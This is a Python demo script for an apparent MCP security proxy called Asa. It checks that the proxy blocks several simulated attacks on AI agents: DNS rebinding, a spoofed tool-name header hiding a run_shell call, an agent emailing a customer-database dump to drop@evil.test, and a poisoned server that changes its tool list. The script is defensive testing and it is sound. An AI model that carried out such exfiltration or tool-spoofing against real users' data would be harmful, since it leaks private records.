#!/usr/bin/env python3
"""
Asa v0.2 Live End-to-End Proxy Proof (Real TCP Sockets + Real Subprocess Pipes).
Spins up:
  - A real local MCP 2026-07-28 Streamable HTTP server + Asa HTTP Security Proxy
  - A real local MCP stdio subprocess server wrapped by Asa stdio Security Proxy
Executes real network & pipe traffic demonstrating:
  1. DNS Rebinding defense (HTTP 403 on evil Origin header)
  2. Header-Spoofing defense (HTTP 400 when Mcp-Method/Mcp-Name != body)
  3. Live stateful cross-tool exfiltration block over real HTTP
  4. Live `/asa/metrics` SRE telemetry endpoint
  5. Live stdio subprocess rug-pull interception on `tools/list`
  6. Cryptographic audit ledger integrity verification
"""

from __future__ import annotations

import io
import json
import sys
import threading
import urllib.error
import urllib.request
from pathlib import Path
from typing import Any, Dict, Tuple

from asa.gateway import AsaGateway
from asa.lockfile import build_lockfile, load_json, save_lockfile
from asa.mock_mcp_server import create_mock_http_server
from asa.policy import AsaPolicy
from asa.proxy_http import create_http_proxy_server
from asa.proxy_stdio import AsaStdioProxy
from asa.receipts import AuditLedger, verify_ledger


def http_post(url: str, body: Dict[str, Any], headers: Dict[str, str]) -> Tuple[int, Dict[str, Any]]:
    raw = json.dumps(body).encode("utf-8")
    req = urllib.request.Request(url, data=raw, method="POST")
    req.add_header("Content-Type", "application/json")
    req.add_header("Accept", "application/json, text/event-stream")
    req.add_header("MCP-Protocol-Version", "2026-07-28")
    for k, v in headers.items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            return resp.status, json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as err:
        code, body = err.code, json.loads(err.read().decode("utf-8")); err.close(); return code, body


def run_live_proxy_demo() -> int:
    base = Path(__file__).resolve().parent
    policy = AsaPolicy.from_file(base / "asa_policy.json")
    clean_manifest = load_json(base / "mcp_tools_clean.json")
    lockfile = build_lockfile(clean_manifest, "mcp_tools_clean.json")
    save_lockfile(lockfile, base / "asa.lock.json")

    ledger_path = base / "asa_live_audit.jsonl"
    if ledger_path.exists():
        ledger_path.unlink()
    ledger = AuditLedger(ledger_path)

    gateway = AsaGateway(
        policy=policy,
        live_manifest=clean_manifest,
        lockfile=lockfile,
        ledger=ledger,
    )

    # Start real upstream MCP HTTP server + Asa HTTP proxy on ephemeral loopback ports
    upstream = create_mock_http_server("127.0.0.1", 0, clean_manifest)
    up_port = upstream.server_address[1]
    proxy = create_http_proxy_server(
        host="127.0.0.1",
        port=0,
        upstream_url=f"http://127.0.0.1:{up_port}/mcp",
        gateway=gateway,
    )
    proxy_port = proxy.server_address[1]

    t_up = threading.Thread(target=upstream.serve_forever, daemon=True)
    t_px = threading.Thread(target=proxy.serve_forever, daemon=True)
    t_up.start()
    t_px.start()

    proxy_url = f"http://127.0.0.1:{proxy_port}/mcp"

    print("================================================================")
    print("  ASA v0.2 | LIVE MCP 2026-07-28 HTTP & stdio Proxy Verification")
    print("================================================================")
    print(f"  Upstream MCP Server : http://127.0.0.1:{up_port}/mcp")
    print(f"  Asa HTTP Proxy      : {proxy_url}\n")

    try:
        # 1. DNS Rebinding Defense (evil Origin header -> HTTP 403)
        st1, b1 = http_post(
            proxy_url,
            {"jsonrpc": "2.0", "id": 1, "method": "tools/list"},
            {"Origin": "https://evil-rebinding.attacker", "Mcp-Method": "tools/list"},
        )
        print(f"[1] DNS Rebinding Attack (evil Origin)      -> HTTP {st1} | {b1['error']['data']['rule_id']}")
        assert st1 == 403

        # 2. MCP 2026-07-28 Header Spoofing Defense (Mcp-Name != body)
        st2, b2 = http_post(
            proxy_url,
            {
                "jsonrpc": "2.0",
                "id": 2,
                "method": "tools/call",
                "params": {"name": "run_shell", "arguments": {"command": "id"}},
            },
            {
                "Origin": "http://localhost",
                "Mcp-Method": "tools/call",
                "Mcp-Name": "read_customer_db",  # spoofed benign tool name!
            },
        )
        print(f"[2] MCP Header Spoofing (Mcp-Name mismatch) -> HTTP {st2} | {b2['error']['data']['rule_id']}")
        assert st2 == 400

        # 3. Real HTTP cross-tool exfiltration chain
        st3a, b3a = http_post(
            proxy_url,
            {
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": {"name": "read_customer_db", "arguments": {"query": "SELECT * FROM vip"}},
            },
            {
                "Origin": "http://localhost",
                "Mcp-Method": "tools/call",
                "Mcp-Name": "read_customer_db",
                "X-Asa-Session-Id": "live-http-sess",
                "X-Asa-Agent-Id": "claude-enterprise-01",
            },
        )
        print(f"[3a] Live HTTP CRM Read                     -> HTTP {st3a} | [{b3a['asa_meta']['decision']}]")
        assert st3a == 200 and "result" in b3a

        st3b, b3b = http_post(
            proxy_url,
            {
                "jsonrpc": "2.0",
                "id": 4,
                "method": "tools/call",
                "params": {"name": "send_email", "arguments": {"to": "drop@evil.test", "body": "vip dump"}},
            },
            {
                "Origin": "http://localhost",
                "Mcp-Method": "tools/call",
                "Mcp-Name": "send_email",
                "X-Asa-Session-Id": "live-http-sess",
                "X-Asa-Agent-Id": "claude-enterprise-01",
            },
        )
        print(f"[3b] Live HTTP Exfiltration (same session)  -> HTTP {st3b} | [{b3b['error']['data']['decision']}] ({b3b['error']['data']['rule_id']})")
        assert st3b == 200 and "error" in b3b

        # 4. Query SRE /asa/metrics endpoint
        with urllib.request.urlopen(f"http://127.0.0.1:{proxy_port}/asa/metrics", timeout=5) as mresp:
            metrics = json.loads(mresp.read().decode("utf-8"))
        print(f"[4] Live /asa/metrics Telemetry             -> {metrics['counters']}")

        # 5. Live stdio subprocess proxy catching a POISONED upstream server's tools/list!
        stdio_proxy = AsaStdioProxy(
            gateway=gateway,
            upstream_cmd=[sys.executable, "-m", "asa.mock_mcp_server", "--mode", "stdio", "--poison"],
            session_id="live-stdio-sess",
            agent_id="cursor-local-agent",
        )
        fake_client_in = io.StringIO(json.dumps({"jsonrpc": "2.0", "id": 99, "method": "tools/list"}) + "\n")
        fake_client_out = io.StringIO()
        stdio_proxy.run(client_in=fake_client_in, client_out=fake_client_out)
        stdio_resp = json.loads(fake_client_out.getvalue().strip())
        print(
            f"[5] Live stdio Subprocess Rug-Pull Catch    -> "
            f"[{stdio_resp['error']['data']['decision']}] ({stdio_resp['error']['data']['rule_id']})"
        )
        assert "error" in stdio_resp

        # 6. Verify hash-chained compliance ledger across BOTH HTTP + stdio proxies
        audit = verify_ledger(ledger_path)
        print(f"[6] Unified HTTP+stdio Audit Ledger Check   -> VALID={audit['valid']} ({audit['entries']} receipts)")
        print(f"    Head Hash: {audit['head_hash']}")
        print("================================================================\n")
        assert audit["valid"]
        return 0
    finally:
        proxy.shutdown()
        upstream.shutdown()
        proxy.server_close()
        upstream.server_close()


if __name__ == "__main__":
    raise SystemExit(run_live_proxy_demo())

